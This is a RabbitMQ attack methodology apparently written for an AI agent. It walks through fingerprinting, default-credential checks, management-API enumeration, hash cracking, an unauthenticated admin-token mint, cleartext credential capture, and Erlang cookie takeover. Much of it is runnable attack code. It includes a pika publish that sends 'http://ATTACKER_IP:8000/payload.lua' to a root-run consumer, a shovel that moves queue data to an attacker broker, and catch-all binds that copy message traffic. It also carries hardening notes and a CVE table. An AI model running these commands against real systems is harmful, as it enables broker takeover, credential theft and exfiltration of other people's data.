---
technology: "RabbitMQ / AMQP"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
last-refresh: 2026-12-03
source: "corpus-grounded THIN (2 writeup files; see internal coverage ledger) + upstream-verified: rabbitmq.com/docs/access-control (default user loopback gating), rabbitmq.com/docs/networking (5672 all interfaces), rabbitmq.com/docs/configure (default_permissions = .* for configure/write/read), RabbitMQ management plugin API docs (15672 endpoints), RabbitMQ clustering docs (Erlang cookie), 2026-11-12. Wave 4 HT enrichment 2026-11-13: amqp-info/mechanism enumeration, RabbitMQ hash auditing (hashcat 1420), topic-copy/stream-replay/event-exchange/passive-declare/shovel-exfil read-side techniques, and CVE-2024-51988 + CVE-2025-50200 (both re-verified against rabbitmq-server GitHub advisories GHSA-pj33-75x5-32j4 and GHSA-gh3x-4x42-fvq8) — rewritten from HackTricks (src/network-services-pentesting/5671-5672-pentesting-amqp.md and 15672-pentesting-rabbitmq-management.md), CC BY-NC 4.0, accessed 2026-11-13. Enrichment 2026-12-03 (FastAPI-standard expansion): where-the-money triage table, VULNERABLE/SECURE config pairs, noise/scope discipline, 2026 advisory quick table, coverage-closeout falsifiable claims, and References trail — current-year advisories verified against the official rabbitmq.com/security list and the GitHub Security Advisories: GHSA-cfvg-5q96-8mhm (unauth OAuth2 token-proxy admin mint, CVSS 9.1), GHSA-c22p-g5xq-x5jm (mgmt-API text/plain CSRF), GHSA-hqjp-fc45-wj4f (LDAP regex ACL widening), GHSA-gpvw-75h5-3wvx / CVE-2026-57217 (topic-auth cross-tenant bypass), GHSA-g58g-82mw-9m3p / CVE-2025-30219 (mgmt-UI stored XSS), accessed 2026-12-03. Erlang/epmd attack techniques intentionally NOT added (pending epmd unit proposal)."
provenance: "hybrid: corpus-grounded (3 ledger rows, internal coverage ledger) + HackTricks enrichment 2026-11-13 + FastAPI-standard expansion 2026-12-03 (triage table, config pairs, scope discipline, 2026 advisory table verified against rabbitmq.com/security + primary GHSA pages, coverage closeout, References); credit in source line"
---

Companion page: [[rabbitmq|RabbitMQ / AMQP overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# RabbitMQ Bug Bounty Methodology

**Scope:** RabbitMQ broker attack surface — AMQP 0-9-1 on 5672, management HTTP API on 15672, Erlang distribution on 25672/4369 — plus message-content abuse (credential troves in queues, privileged consumers). **Out of scope:** Apache ActiveMQ/Qpid (different brokers), Kafka ([[kafka]]), Redis-as-queue patterns, application-level AMQP client bugs.

**Authorization:** presume written permission. Publishing messages enters real business flows; draining queues can drop production data. DESTRUCTIVE flags mark queue/message-mutating steps.

**Reality note:** one engagement carries the full chain (cleartext capture → creds → publish → root-run consumer); the other contributes the banner/distribution-port fingerprint only. Management-API details are upstream-carried.

## Where the money is (triage priority)

RabbitMQ is not a web app — the severity ladder is "how close does this get me to code execution or to every tenant's messages." Work top-down; most real findings sit in the top five rows.

| Priority | Class | Typical RabbitMQ shape | Severity |
|---|---|---|---|
| 1 | Publish-to-privileged-consumer RCE | A root/service consumer acts on message bodies (plugin loader, shell-out, deserializer); a `basic_publish` is code execution by proxy | Critical |
| 2 | Erlang cookie → distribution takeover | `.erlang.cookie` readable + 25672/4369 reachable → peer-node trust, full broker control, no AMQP creds needed | Critical |
| 3 | Unauth / pre-auth admin mint (current-year) | OAuth2 token-endpoint proxy mints admin tokens with no credentials (GHSA-cfvg-5q96-8mhm); token works on both 15672 and 5672 | Critical |
| 4 | Cleartext credential capture on 5672 | PLAIN SASL in the handshake, no TLS by default → working broker logins straight off the wire | High–Critical |
| 5 | Message-content data exposure | Queues/streams carry tokens, PII, credentials, job payloads; read-side copy/replay collects without draining | High |
| 6 | Default / reused credentials | `guest:guest` where `loopback_users` was relaxed; broker creds reused from config/env/repos | High |
| 7 | Topic-authorization bypass / cross-tenant routing | Weak topic permissions + CVE-2026-57217 Khepri error-collapses-to-allow → bind/publish outside your regex | High |
| 8 | Management-API authz gaps | Queue delete skipping `configure` (CVE-2024-51988); cross-vhost status disclosure (CVE-2026-66076) | Medium–High |
| 9 | Credential leak via error/log paths | Basic `Authorization` header logged on error (CVE-2025-50200); LDAP regex ACL widening (GHSA-hqjp-fc45-wj4f) | Medium–High |
| 10 | Management-UI CSRF / XSS | `text/plain` CSRF on the API (GHSA-c22p-g5xq-x5jm); stored XSS via vhost name (CVE-2025-30219) | Medium |
| 11 | Unauthenticated inventory / DoS | 15692 Prometheus metrics; stream-listener frame DoS (CVE-2026-57220); version banners | Low–Medium |

Phases 1–2 build the target map; Phases 3–6 are where the payouts are; Phase 7 is defense/validation. Work them in order on a fresh target.

## Decision tree (one screen)

1. `15672 open http` (management UI) → Phase 3 (guest:guest from localhost; cred hunt remotely).
2. `5672 open amqp` only → Phase 2 fingerprint → Phase 4 (capture) or Phase 5 (auth + publish).
3. Local shell on the broker host → Phase 3 guest works + `rabbitmqctl` + Phase 6 cookie.
4. Any AMQP credentials (pcap, config, env) → Phase 5 enumerate-then-publish.

## Phase 1 — Fingerprinting

```bash
nmap -p4369,5672,15672,25672,1883,61613 -sV 198.51.100.10
```

Read: `5672/tcp open amqp RabbitMQ 3.7.8 (0-9)` is the version banner (observed banners: 3.7.8 and 3.8.9). 15672 = management plugin loaded (HTTP); 4369 = epmd, names registered Erlang nodes; 25672 = inter-node distribution; 1883/61613 = MQTT/STOMP listeners (same user database, more cleartext handshakes). Same-broker extras worth a probe when the port map allows: 15674/15675 (Web STOMP/Web MQTT over WebSockets) and 15692 (Prometheus metrics endpoint — often unauthenticated inventory). Presence of the `rabbitmq` system user in `/etc/passwd` (`rabbitmq:x:...:RabbitMQ messaging server,,,:/var/lib/rabbitmq:`) confirms the install from a foothold (field-observed).

The `amqp-info` NSE (`nmap -sV --script amqp-info -p 5672 198.51.100.10`) reads the connection banner without credentials: product/version, copyright, and — most useful — the advertised SASL `mechanisms` and capability list (`publisher_confirms`, `basic.nack`, `consumer_cancel_notify`), which frames what an authenticated session can abuse.

**Decision point.** The port map routes the rest of the engagement: 15672 present → Phase 3 first (the API is the fastest map); 5672-only with no 5671/`amqps` → Phase 4 (capture is viable, TLS is off); 4369+25672 reachable off-host → keep Phase 6 warm (cookie takeover needs no AMQP creds). **Evidence to capture:** the raw `nmap -sV` line with the `RabbitMQ <ver> (0-9)` banner and the full port list — the version string gates every CVE row in the quick table, so record it verbatim, not paraphrased.

## Phase 2 — Auth fork

- **Default `guest:guest`**: works ONLY from loopback by default (`loopback_users` gating — upstream access-control docs: remote default-user connections are refused). Test remotely (cheap), then prioritize any local execution.
- **Relaxed config**: operators who set `loopback_users = none` (or `default_user`/`default_pass` overrides in rabbitmq.conf) reopen guest over the network — try the pair against 15672 and 5672 before moving on; do not assume the gate.
- **Real users**: app configs, env vars, deployment YAMLs, and message-broker connection strings (`amqp://user:***@host/vhost`) in repos; credential reuse from other services on the host (observed: one broker password appeared in captured traffic only — brokers rarely share passwords with SSH, but always check).

**2b. Mechanism enumeration on the wire.** PLAIN and AMQPLAIN are enabled by default; ANONYMOUS, where the operator enabled it, maps to `anonymous_login_user` (defaulting to `guest` — an empty username/password connect is worth one attempt); EXTERNAL appears with TLS and shifts the problem to certificate impersonation. Any Python AMQP client dumps the full advertisement before authenticating:

```python
import amqp
conn = amqp.Connection(host='198.51.100.10', port=5672, virtual_host='/')
conn.connect()
print(conn.mechanisms)                    # SASL mechanisms the broker will accept
for k, v in conn.server_properties.items(): print(k, v)
```

On 5671, `openssl s_client -alpn amqp -connect 198.51.100.10:5671 -tls1_3 -msg </dev/null` reads the certificate chain, TLS versions, and whether mutual TLS is demanded — before you commit to a credential strategy. With a low-priv shell on the host, `rabbitmq-diagnostics -q listeners` names every listener and port without touching the broker. RabbitMQ 4.x additionally serves native AMQP 1.0 on the same 5672/5671 listeners; from a 1.0 client, targeting `/queues/<queue>` publishes through the internal `amq.default` exchange — still gated by write permission on that exchange and the queue existing.

**Config pair — the loopback gate.** The single misconfiguration that turns the famous default pair back into a network credential:

```ini
# VULNERABLE (rabbitmq.conf) — guest:guest now works from any source IP
loopback_users = none          # removes the host-local restriction entirely
# or, equivalently, a network-reachable custom default:
# default_user = admin
# default_pass = admin

# SECURE — default user stays host-local (the shipped default), or is deleted
loopback_users.guest = true    # guest refused off-loopback (upstream default)
# better: delete the default user and provision per-app accounts
#   rabbitmqctl delete_user guest
```

Test the gate, do not assume it: one unauthenticated `curl -s -o /dev/null -w '%{http_code}' -u guest:guest http://198.51.100.10:15672/api/whoami` from off-host costs a single request — `200` means the gate is open (finding), `401` means it held. **Evidence:** the exact request and its status code; if `200`, the `/api/whoami` body showing the `administrator` tag.

## Phase 3 — Management API and UI (15672)

```bash
# from the broker host (guest works on loopback):
curl -s -u guest:guest http://127.0.0.1:15672/api/overview | jq '.rabbitmq_version,.cluster_name'
curl -s -u guest:guest http://127.0.0.1:15672/api/users       | jq '.[].name,.tags'
curl -s -u guest:guest http://127.0.0.1:15672/api/vhosts
curl -s -u guest:guest http://127.0.0.1:15672/api/queues | jq '.[] | {vhost,name,messages}'
curl -s -u guest:guest http://127.0.0.1:15672/api/exchanges | jq '.[].name'
curl -s -u guest:guest http://127.0.0.1:15672/api/definitions -o definitions.json   # full export: users, vhosts, permissions, topology
```

`/api/definitions` is the one-shot export (users, permissions, bindings, queues) — the entire topology in one JSON. With a shell, `rabbitmqctl list_users`, `list_vhosts`, `list_queues name messages consumers`, and `list_exchanges` are the same map from CLI (run as root/service user; note `rabbitmqctl list_user_permissions <user>` for the vhost context). DESTRUCTIVE: management API writes (delete queue/purge) — avoid; you want the map, not the outage.

**3b. Auditing internal password hashes.** The internal authentication backend stores salted hashes — SHA-256 by default, SHA-512 or legacy MD5 if configured (`password_hashing_module` decides; check it before picking a cracking mode). RabbitMQ's base64 blob is `salt || digest`; hashcat mode 1420 (`sha256($salt.$pass)`) eats it once the salt is split out and hexed:

```bash
printf '%s' '<base64_hash>' | base64 -d | xxd -p -c 128 | perl -pe 's/^(.{8})(.*)/$2:$1/' > hash.txt
hashcat -m 1420 --hex-salt hash.txt wordlist
```

The first 8 hex chars are the 4-byte salt; the rest is the digest. Hashes come from `/api/definitions`, `rabbitmqctl list_users` output on the host, or a mnesia backup. `password_hashing_module` can also be `rabbit_password_hashing_sha512` (hashcat `-m 1710`, `sha512($salt.$pass)`) or legacy `rabbit_password_hashing_md5` — read the module from `/api/definitions` (`rabbit_version`/config) or the config file before choosing the mode; a wrong mode wastes the whole run.

**3c. Unauthenticated admin-token mint via the OAuth2 token-endpoint proxy (current-year, CVSS 9.1).** Where the broker is configured for OAuth2 management auth — both `rabbitmq_management` and `rabbitmq_auth_backend_oauth2` enabled with `management.oauth_client_secret` set — the route `/js/oidc-oauth/token-endpoint/<resource-server-id>` is registered WITHOUT an authentication context (the handler never implements the `is_authorized/3` callback the other management resources carry). It blindly forwards the caller's form body to the IdP's token endpoint and appends the broker's confidential client secret when the caller omits one, relaying `grant_type` and `scope` unchanged. An anonymous POST therefore makes the broker act as its own confidential OAuth2 client and hands you back a signed JWT with attacker-chosen scope:

```bash
# single unauthenticated request — no credentials sent
curl -s -X POST \
  'http://198.51.100.10:15672/js/oidc-oauth/token-endpoint/rabbitmq' \
  --data 'grant_type=client_credentials&scope=rabbitmq.tag:administrator' | jq .access_token
# then prove the tag, do NOT create users on a live target:
curl -s -H "Authorization: Bearer <access_token>" http://198.51.100.10:15672/api/whoami | jq '.tags'
# -> ["administrator"]   = confirmed
```

The minted token validates on the management API AND in the SASL PLAIN password position on 5672 (audience validation is not bound to the listening plane), so one unauthenticated request is a full-broker primitive across both planes. **Gate it by version:** affected `>= 4.4.0 < 4.4.1`, `>= 4.3.3 < 4.3.8`, `>= 4.2.9 < 4.2.13` (fixed 4.4.1 / 4.3.8 / 4.2.13; GHSA-cfvg-5q96-8mhm). CWE-306, no operator misconfiguration involved — the documented OAuth2 setup is the vulnerable one. **Scope discipline:** `/api/whoami` returning `administrator` is a complete, non-destructive PoC — stop there; creating users or publishing is state-changing and unnecessary to prove impact. Note the sibling 4.4.0 auth-cache bug (GHSA-6q46-pxw7-rfv2): expired OAuth JWTs are accepted for new management operations, so a stale token you already hold may still work.

**3d. Management-API CSRF and cross-vhost disclosure.** Two more management-plugin findings to gate by version:

- **`text/plain` CSRF (GHSA-c22p-g5xq-x5jm, High).** The API interprets a `text/plain` body as JSON, and `text/plain` is a CORS-"simple request" that fires cross-site with cookies and no preflight — a malicious page can drive state-changing management calls in a browser-authenticated operator's session. Affected 3.13.x/4.1.x/4.2.x/4.3.x/4.4.0 below the 2026-11 fixes (4.4.1 / 4.3.8 / …). Probe shape (only against a target you are authorized to, with a session you legitimately hold): `curl -i -X POST http://127.0.0.1:15672/api/... -H 'Content-Type: text/plain' -b "<mgmt session cookie>" --data '{...}'` — a `2xx` on a state-changing path is the finding; mirror the FastAPI CVE-2021-32677 pattern in the report.
- **Cross-vhost status disclosure (CVE-2026-66076 / GHSA-j45q-v7g2-82ph, Medium).** The management plugin leaks quorum-queue status and stream tracking across vhost boundaries, so a user scoped to one vhost reads operational metadata about others. Fixed 3.13.15 / 4.0.20 / 4.1.11 / 4.2.6 / 4.3.0.

## Phase 4 — Cleartext capture on 5672 (the observed chain)

```bash
# on-host (wireshark group suffices for dumpcap — field-observed):
tshark -i any -w /tmp/capture.pcap "port 5672"
# exfil the pcap, then:
tshark -r capture.pcap -Y amqp -z follow,tcp,ascii,0    # Connection.Start-Ok carries PLAIN creds
```

The AMQP 0-9-1 handshake (`Protocol-Header → Connection.Start → Connection.Start-Ok`) sends PLAIN SASL credentials unencrypted — follow the TCP stream and read `user\0password` straight out (observed: one captured stream yielded subscriber emails + passwords → user pivot → later broker creds). Same logic applies to on-path positions and to any broker without TLS listeners (`amqps`/5671 absent from nmap).

**Precondition:** a capture position — an on-host NIC (wireshark-group membership lets `dumpcap`/`tshark` run without root, the observed pivot) or an authorized on-path tap on the segment. **Expected output:** in the followed stream the `Connection.Start-Ok` frame carries the SASL response as `\0user\0password` (a leading NUL, then username, NUL, password); Wireshark's AMQP dissector labels it `mechanism: PLAIN` / `response:`. **Evidence:** the pcap, the decoded `user\0password` bytes (redact the password value in the report body — reference it, do not paste cleartext customer credentials), and the subsequent successful login proving the captured pair works. **Scope discipline:** capture only long enough to catch one handshake; a broker under load emits a handshake within seconds, so a multi-minute capture is both unnecessary and more customer data at rest than the proof needs.

## Phase 5 — Authenticated publish (privilege by proxy)

With any broker login, enumerate as the user (their vhosts, queues, bindings), then publish — the consumer's privilege becomes yours:

```python
# observed shape — pika, verbatim
import pika
creds = pika.PlainCredentials('user', 'password')
params = pika.ConnectionParameters('198.51.100.10', 5672, '/', creds)   # '/' = default vhost
conn = pika.BlockingConnection(params)
ch = conn.channel()
ch.basic_publish(exchange='plugin_data', routing_key='', body='http://ATTACKER_IP:8000/payload.lua')
conn.close()
```

The observed escalation: root's cron ran `amqp-com` (a consumer loading Cuberite Lua plugins) every minute; a published URL was fetched and executed as root — message queue → arbitrary code. Map the pattern: process enumeration (pspy on cron-spawned consumers), queue/exchange names from Phase 3 or the pcap (`plugin_data`), then a benign canary payload (write a file to /dev/shm — one engagement did exactly this) before the real one. Delivery detail from the field: egress-filtered targets still work via SSH remote port-forward (`ssh -R 8000:127.0.0.1:8000 ...`) letting the broker fetch your payload. DESTRUCTIVE: the payload executes with consumer privilege — scope RCE first.

Also: **read the messages**. Queues carry commands, tokens, files-in-transit, and credentials (jobs payloads, SMTP relays, chat); a `basic_get`/management-UI peek is often the fastest data source once authenticated. DESTRUCTIVE on ack'd queues — prefer peek APIs that requeue.

**5b. Read-side techniques beyond a `basic_get`.** With any real login, the protocol offers quieter and broader collection than draining queues:

- **Copy flows without consuming them.** Declare a temporary exclusive queue and bind it to a topic exchange with a catch-all key (`#`, or `audit.#` / `payments.*` to focus): every matching publish delivers a COPY to you while the original consumers keep working — nothing looks consumed. Permission shape: creating the queue needs `configure`, the binding needs `write` on the exchange plus `read` on the queue, consuming needs `read`. Topic authorization is weaker than defenders expect: on fresh installs with no explicit topic permissions set, the NORMAL resource permissions alone authorize topic-exchange traffic — broad `#` binds frequently work for accounts meant to touch one narrow subject. Current-year amplifier (gate by version): **CVE-2026-57217 / GHSA-gpvw-75h5-3wvx** — topic-permission lookups that error out in the Khepri metadata store collapse to `undefined`, which the internal backend treats as ALLOW, so restricted topic writes and binds pass through during metadata-store failures (cross-tenant routing-key bypass). Affected `>= 3.13.0 < 3.13.15`, `>= 4.0.0 < 4.0.21`, `>= 4.1.0 < 4.1.11`, `>= 4.2.0 < 4.2.6`; fixed 3.13.15 / 4.0.21 / 4.1.11 / 4.2.6. A related low-severity sibling (GHSA-8c56-38wg-g99q) routes through a dead-letter exchange to skip topic-level (not resource-level) checks.
- **Stream queues replay history.** A queue with `x-queue-type=stream` is an append-only log, not a destructive queue: messages survive consumption, and a reader can attach from the first message, a numeric offset, or a timestamp (`arguments={'x-stream-offset': 'first'}` in pika's `consume`). A stolen read-capable account recovers historical jobs, tokens, and payloads long after the original consumers processed them. Spot stream queues in the management UI or via `rabbitmqadmin queues list name type arguments`, then immediately test replay.
- **The event exchange as a live recon feed.** Where the `rabbitmq_event_exchange` plugin is enabled, internal broker events are republished to the topic exchange `amq.rabbitmq.event`; bind a temporary queue to `user.#`, `queue.#`, or `connection.#` and failed logins, new queues, and admin activity stream past you in near real time. Event bodies are empty — read the headers and routing keys.
- **Passive-declare oracle (RabbitMQ >= 4.3.1).** Passive `queue.declare`/`exchange.declare` calls require at least one matching permission on the target object; `NOT_FOUND` (no such object) versus `ACCESS_REFUSED` (object exists, outside your permission regex) is a name-existence oracle that costs nothing.
- **Exfil by shovel.** rabbitmqadmin-ng (the v2 self-contained CLI) declares broker-side shovels: `rabbitmqadmin shovels declare_amqp091 --name loot --source-uri amqp://user:***@198.51.100.10:5672/%2f --destination-uri amqp://attacker:***@ATTACKER_IP:5672/%2f --source-queue transactions --destination-queue stolen` turns the TARGET broker into the exfiltration engine — it pumps its own queue to yours. `health_check port_listener --port 5672` proves a listener exists (not whether it is plaintext or reachable — verify separately).

```python
# the copy-without-consuming pattern in pika:
ch.queue_declare(queue='loot', exclusive=True, auto_delete=True)
ch.queue_bind(queue='loot', exchange='amq.topic', routing_key='#')
for method, props, body in ch.consume('loot', inactivity_timeout=5):
    if body: print(method.routing_key, body)
```

Republishing with flipped `basic_publish` arguments is the forge/replay direction — the same visibility into flows makes message forgery against downstream consumers possible.

**5c. Two HTTP-API bugs to gate by version** (both verified against the vendor's GitHub advisories):

- **CVE-2024-51988** — queue deletion via the HTTP API skipped the `configure` permission check. Open-source RabbitMQ AFTER 3.12.7 and BEFORE 3.12.11 (fixed 3.12.11): any user with valid credentials, SOME permission on the vhost, and management-API access can `DELETE /api/queues/%2F/<name>` queues they have no right to delete — targeted DoS by wiping a payments/processing queue. Tanzu builds carry their own ranges; check the advisory for those.
- **CVE-2025-50200** — the management API logs the full Basic `Authorization` header when a request errors (a nonexistent-queue GET is the classic trigger). Affects 3.13.0–3.13.7 and 4.0.0–4.0.7 (fixed 3.13.8 / 4.0.8). With filesystem access, `grep -R "Authorization:" /var/log/rabbitmq` and base64-decode the hits — credentials of every user whose request tripped the path. Do NOT deliberately submit third-party creds to the vulnerable endpoint; you would be manufacturing another plaintext copy.

**5d. Code pairs — the two failure modes behind this phase.**

*Over-broad permissions (what makes copy/replay/forge possible).* RabbitMQ permissions are three regexes — `configure`, `write`, `read` — per user per vhost; the default user ships with `.*` on all three (upstream `default_permissions`). An app account that inherits `.*` can declare, bind, publish, and consume anywhere in the vhost:

```bash
# VULNERABLE — one app user with full-vhost regexes (configure/write/read all .*)
rabbitmqctl set_permissions -p / app_worker '.*' '.*' '.*'
#   → can bind a catch-all '#' queue, replay streams, forge to any exchange

# SECURE — least privilege scoped to exactly the resources the app touches
rabbitmqctl set_permissions -p / app_worker \
  '^app_worker-.*' '^(orders|app_worker-.*)$' '^(orders|app_worker-.*)$'
#   configure only its own temp queues; write/read only the orders it owns
# plus explicit topic permissions so '#' binds are refused:
rabbitmqctl set_topic_permissions -p / app_worker amq.topic '^orders\.' '^orders\.'
```

Test from a captured account: attempt a `queue_bind` to `amq.topic` with routing key `#`. Success (the bind returns, copies flow) is the over-privilege finding; `ACCESS_REFUSED` is the scoped-permission behavior.

*Consumer privilege (what turns a publish into RCE).* The consuming process's privilege becomes the publisher's — the Phase 5 escalation in one line of config:

```ini
# VULNERABLE — the consumer unit runs as root and acts on message bodies
# /etc/systemd/system/amqp-worker.service
[Service]
User=root                      # publish → executes with root
ExecStart=/usr/local/bin/consumer   # loads/evals/shells-out on the payload

# SECURE — dedicated unprivileged user, no shell-out on untrusted bodies
[Service]
User=amqp-worker
Group=amqp-worker
# and in the consumer: treat message bodies as data, never as a path/command/pickle
```

The field lesson: a root cron consumer (`amqp-com`) fetched and executed whatever URL arrived on an exchange — the fix is never "validate the message harder," it is "the consumer is not root." **Report angle:** name the consuming unit and its `User=`; the privilege of that process IS the severity.

## Phase 6 — Erlang distribution takeover

```bash
# on-host as/after the rabbitmq service user:
cat /var/lib/rabbitmq/.erlang.cookie      # 20-char shared secret
# off-host with the cookie + epmd (4369) reachable:
erl -sname attacker -cookie <COOKIE> -remsh rabbit@targethost
```

The cookie authenticates inter-node traffic (upstream: clustering docs); possession equals peer-node trust — full control of the broker (all vhosts, definitions, message access) without any AMQP credential. Requires the cookie file (service-user read or backup trove) and network reach to the distribution port 25672 (epmd 4369 for discovery). Mnesia paths under `/var/lib/rabbitmq/mnesia/rabbit@<host>/` (observed: disk-usage stats) give you the exact node name for `-remsh`.

## Phase 7 — Defense and validation notes

- **Finding shape:** capture screenshot (credentials visible in stream) + successful management/API login + the consumer-privilege proof (canary file path, `id` output). For cookie takeover: cookie file path + connected-node banner.
- **Defender telemetry (note and avoid):** management logins from `guest` off-loopback (config audit alarm), AMQP handshakes observed by EDR captures, new queue consumers binding to operational exchanges, epmd/distribution connections from unmanaged IPs.
- **Hardening:** delete or rename the default user (or keep loopback_users strict); TLS on 5671/management; per-app users with per-vhost least permissions; consumers never root (the field lesson); cookie file mode 600 and unique per estate; management API behind authenticated proxy.

## Noise and scope discipline (what NOT to do at volume)

RabbitMQ sits in production data paths; the failure mode here is not a blocked IP, it is dropped messages and a paged on-call. Single-request, read-biased, gated.

- **Never drain a queue to read it.** `basic_get` with auto-ack, `rabbitmqctl purge_queue`, or a greedy consumer removes messages real services are waiting on. Prefer the copy-without-consuming bind (Phase 5b), stream replay (non-destructive by design), or a management-UI peek that requeues. If you must `basic_get`, set `no_ack=false` and never ack.
- **Do not publish at volume, or to live business exchanges, to "test."** One benign canary (write a file to `/dev/shm`, emit a unique string) proves the publish primitive; a loop of publishes injects into real flows. State-changing publishes are explicitly gated — get sign-off, send one.
- **No credential stuffing against 5672/15672.** Each failed AMQP auth is a logged connection churn and, on some stacks, a throttle; a handful of targeted guesses (default pair, creds found in config) is the whole budget. There is no "spray 10k passwords" step in this methodology.
- **Do not create persistent topology.** Exclusive, auto-delete queues (Phase 5b) vanish when your connection closes; a durable queue or a broker-side shovel (Phase 5b exfil) survives you and is both noisy and a cleanup liability. If you declare a shovel for a PoC, delete it (`rabbitmqadmin ... delete`) and record that you did.
- **Capture only one handshake, not a session.** See Phase 4 — a multi-minute pcap is more customer data at rest than any proof needs.
- **Prometheus/metrics scraping is low-rate.** 15692 is unauthenticated inventory, not a load target; one scrape, not a polling loop.
- **CVE confirmation stops at the oracle.** `/api/whoami` returning `administrator` (3c), an `ACCESS_REFUSED`→`undefined` allow (CVE-2026-57217), a `200` on a `text/plain` POST (3d) — each is a complete PoC. Creating users, deleting queues, or exfiltrating messages past the proof is destructive and unnecessary.

## Known CVE quick table (verified)

Weighted to current-year advisories that define a live technique; older entries are one line of context. All 2026 rows cross-checked against the official rabbitmq.com/security list and the GitHub Security Advisories (CVE IDs for the 2026-11 batch were still pending at publication — track by GHSA). Always gate on the version banner from Phase 1; audit the *deployed* build, not a changelog.

| Component | CVE / GHSA | Problem (attacker view) | Fixed |
|---|---|---|---|
| rabbitmq-server (mgmt + oauth2) | GHSA-cfvg-5q96-8mhm (Critical, CVSS 9.1, CVE pending) | Unauthenticated OAuth2 token-endpoint proxy mints admin-scoped JWTs with no credentials; token works on both 15672 and 5672 (3c) | 4.4.1 / 4.3.8 / 4.2.13 |
| rabbitmq-server (mgmt) | GHSA-c22p-g5xq-x5jm (High, CVE pending) | `text/plain` body parsed as JSON + preflight-exempt → CSRF on the management API against a browser-authenticated operator (3d) | 4.4.1 / 4.3.8 / 4.2.13 / 4.1.18 / 3.13.22 |
| rabbitmq-server (LDAP backend) | GHSA-hqjp-fc45-wj4f (Medium, CVE pending) | LDAP backend interpolates identity variables into authorization regexes unescaped — a crafted username widens its own ACL | 4.4.1 / 4.3.8 / 4.2.13 / 4.1.18 / 3.13.22 |
| rabbitmq-server (topic authz) | CVE-2026-57217 / GHSA-gpvw-75h5-3wvx (High) | Khepri topic-permission lookup errors collapse to `undefined` = ALLOW → cross-tenant routing-key bypass on restricted topic writes/binds (Phase 5b) | 3.13.15 / 4.0.21 / 4.1.11 / 4.2.6 |
| rabbitmq-server (mgmt) | CVE-2026-66076 / GHSA-j45q-v7g2-82ph (Medium) | Cross-vhost disclosure of quorum-queue status and stream tracking via the management plugin (3d) | 3.13.15 / 4.0.20 / 4.1.11 / 4.2.6 / 4.3.0 |
| rabbitmq-server (stream listener) | CVE-2026-57220 (High) | Stream listener ignores the frame-size limit during authentication → unauthenticated memory-exhaustion DoS | 4.2.6 |
| rabbitmq-server (mgmt UI) | CVE-2026-57214 (High) | Stored XSS in the management UI | 4.2.5 |
| rabbitmq-server (mgmt API) | CVE-2024-51988 / GHSA-pj33-75x5-32j4 | HTTP-API queue deletion skips the `configure` permission check → any credentialed user with some vhost permission wipes queues (targeted DoS) | 3.12.11 |
| rabbitmq-server (mgmt API) | CVE-2025-50200 / GHSA-gh3x-4x42-fvq8 | Full Basic `Authorization` header logged on request error → credential harvest from `/var/log/rabbitmq` with filesystem access | 3.13.8 / 4.0.8 |
| rabbitmq-server (mgmt UI) | CVE-2025-30219 / GHSA-g58g-82mw-9m3p (Medium) | Stored XSS: unescaped vhost name in the failed-vhost-start notification executes in an operator's browser | 3.13.8 / 4.0.3 |

Context (older, one line each): the Erlang `.erlang.cookie` takeover (Phase 6) is a design property, not a CVE — it needs no patch, only file-mode and network hygiene. Client-library 2026 advisories exist too (rabbitmq-dotnet-client < 7.3.0: `amqps://` URIs silently skip TLS hostname verification, GHSA-7xr9-fg47-hh5x) — relevant when the *client* is your target, not the broker.

## Coverage closeout — falsifiable claims

Know when you are done, and defend it by stating claims you actively tried to *disprove* and could not. A claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the request, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The default `guest` account authenticates over the network | off-loopback `/api/whoami` with `guest:guest` returns 401 (loopback gate held) |
| An unauthenticated caller mints a privileged token | the OAuth2 token-endpoint path is absent/auth-gated, or the build is ≥ the 3c fix line |
| Broker credentials cross 5672 in cleartext | 5671/`amqps` is the only data listener, or captured handshakes show no PLAIN response (TLS/EXTERNAL only) |
| A captured/low-priv account can read another tenant's messages | catch-all `#` binds and cross-vhost reads return `ACCESS_REFUSED`; stream replay denied |
| Publishing to a reachable exchange reaches a privileged consumer | every consumer of every reachable exchange runs unprivileged (no root/service `User=` on the units) |
| The Erlang cookie is readable and the distribution port is reachable | cookie file is mode 600 / unreadable to your foothold, or 25672/4369 is firewalled from your position |
| The management API leaks credentials or cross-vhost data on error paths | error responses/logs carry no `Authorization` header; vhost-scoped calls expose only their own vhost |
| A single request can deny service | frame/body/connection limits hold under the one authorized probe (no stream-frame or metrics amplification) |

The claim you can rarely close from outside: **plaintext-on-the-wire when TLS terminates at a proxy and the broker speaks AMQP in clear on the internal segment.** Name it as a deployment requirement on the operator, not a property you verified end-to-end.

## Appendix A — Tooling (named in prose)

- **nmap** — the 4369/5672/15672/25672 (+1883/61613) port map with the `amqp` version banner.
- **tshark / Wireshark / dumpcap** — AMQP cleartext capture and TCP-stream following (observed chain).
- **curl / jq** — the entire management HTTP API surface.
- **rabbitmqctl / rabbitmqadmin** — CLI enumeration and definitions export with host access.
- **pika** (Python AMQP client) — authenticated publish PoCs; any AMQP client (e.g. amqp-utils CLI tools) substitutes.
- **Erlang runtime (`erl -remsh`)** — distribution takeover with the cookie.
- **pspy** — cron-spawned consumer discovery on the host (observed: the amqp-com unmasking).
- References: RabbitMQ docs — access-control (default-user gating), networking (ports), management plugin (HTTP API), clustering (Erlang cookie) — all upstream-verified for this page.

## Appendix B — Quick reference

```bash
# ports + banner
nmap -p4369,5672,15672,25672 -sV 198.51.100.10
# management map (loopback guest)
curl -s -u guest:guest http://127.0.0.1:15672/api/queues | jq '.[] | {vhost,name,messages}'
curl -s -u guest:guest http://127.0.0.1:15672/api/definitions -o all.json
# capture creds (observed)
tshark -i any -w /tmp/capture.pcap "port 5672"
# publish canary (pika) → consumer privilege → cookie
cat /var/lib/rabbitmq/.erlang.cookie
```

## References

Primary sources consulted for this methodology; current-year rows verified 2026-12-03.

- RabbitMQ security advisory list (vendor, authoritative) — https://www.rabbitmq.com/security
- RabbitMQ docs: access control (default-user loopback gating) — https://www.rabbitmq.com/docs/access-control
- RabbitMQ docs: networking (5672 on all interfaces by default) — https://www.rabbitmq.com/docs/networking
- RabbitMQ docs: configuration (`default_permissions` = `.*` configure/write/read; `loopback_users`) — https://www.rabbitmq.com/docs/configure
- RabbitMQ docs: management plugin (15672 HTTP API) — https://www.rabbitmq.com/docs/management
